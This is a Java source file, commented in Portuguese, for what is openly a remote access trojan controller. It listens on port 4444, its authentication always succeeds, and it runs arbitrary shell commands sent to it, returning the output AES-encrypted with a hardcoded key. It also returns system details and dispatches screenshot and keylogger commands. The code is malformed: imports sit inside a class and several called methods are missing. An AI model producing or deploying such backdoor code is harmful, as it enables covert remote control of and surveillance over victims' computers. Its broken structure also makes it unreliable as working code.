public class controladora {

import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import java.io.*;
import java.net.*;
import java.util.Base64;

    public class Controller {
        private static final String AES_KEY = "c2VjdXJlLWtleS0xMjM0NTY3ODkwMTIzNDU2Nzg5MA=="; // Chave base64
        private static final int PORT = 4444;

        public static void main(String[] args) {
            try (ServerSocket serverSocket = new ServerSocket(PORT)) {
                System.out.println("Controller iniciado na porta " + PORT);

                while (true) {
                    Socket clientSocket = serverSocket.accept();
                    new Thread(() -> handleClient(clientSocket)).start();
                }
            } catch (Exception e) {
                e.printStackTrace();
            }
        }

        private static void handleClient(Socket clientSocket) {
            try {
                DataInputStream dis = new DataInputStream(clientSocket.getInputStream());
                DataOutputStream dos = new DataOutputStream(clientSocket.getOutputStream());

                // Autenticação
                String auth = dis.readUTF();
                if (!authenticate(auth)) {
                    dos.writeUTF("AUTH_FAILED");
                    return;
                }

                dos.writeUTF("AUTH_SUCCESS");

                // Loop principal
                while (true) {
                    String command = dis.readUTF();
                    executeCommand(clientSocket, dos, command);
                }
            } catch (Exception e) {
                e.printStackTrace();
            }
        }

        private static boolean authenticate(String token) {
            // Implemente lógica de autenticação
            return true;
        }

        private static void executeCommand(Socket clientSocket, DataOutputStream dos, String command) throws Exception {
            switch (command) {
                case "info":
                    sendSystemInfo(dos);
                    break;
                case "screenshot":
                    captureAndSendScreen(dos);
                    break;
                case "keylog_start":
                    startKeyLogger(dos);
                    break;
                case "keylog_stop":
                    stopKeyLogger(dos);
                    break;
                default:
                    executeShellCommand(dos, command);
            }
        }

        private static void sendSystemInfo(DataOutputStream dos) throws Exception {
            StringBuilder info = new StringBuilder();
            info.append("OS: ").append(System.getProperty("os.name")).append("\n");
            info.append("User: ").append(System.getProperty("user.name")).append("\n");
            info.append("IP: ").append(InetAddress.getLocalHost().getHostAddress()).append("\n");

            dos.writeUTF(encrypt(info.toString()));
        }

        private static void executeShellCommand(DataOutputStream dos, String command) throws Exception {
            Process process = Runtime.getRuntime().exec(command);
            BufferedReader reader = new BufferedReader(new InputStreamReader(process.getInputStream()));
            StringBuilder output = new StringBuilder();

            String line;
            while ((line = reader.readLine()) != null) {
                output.append(line).append("\n");
            }

            dos.writeUTF(encrypt(output.toString()));
        }

        private static String encrypt(String data) throws Exception {
            SecretKeySpec keySpec = new SecretKeySpec(Base64.getDecoder().decode(AES_KEY), "AES");
            Cipher cipher = Cipher.getInstance("AES");
            cipher.init(Cipher.ENCRYPT_MODE, keySpec);
            return Base64.getEncoder().encodeToString(cipher.doFinal(data.getBytes()));
        }
    }
}
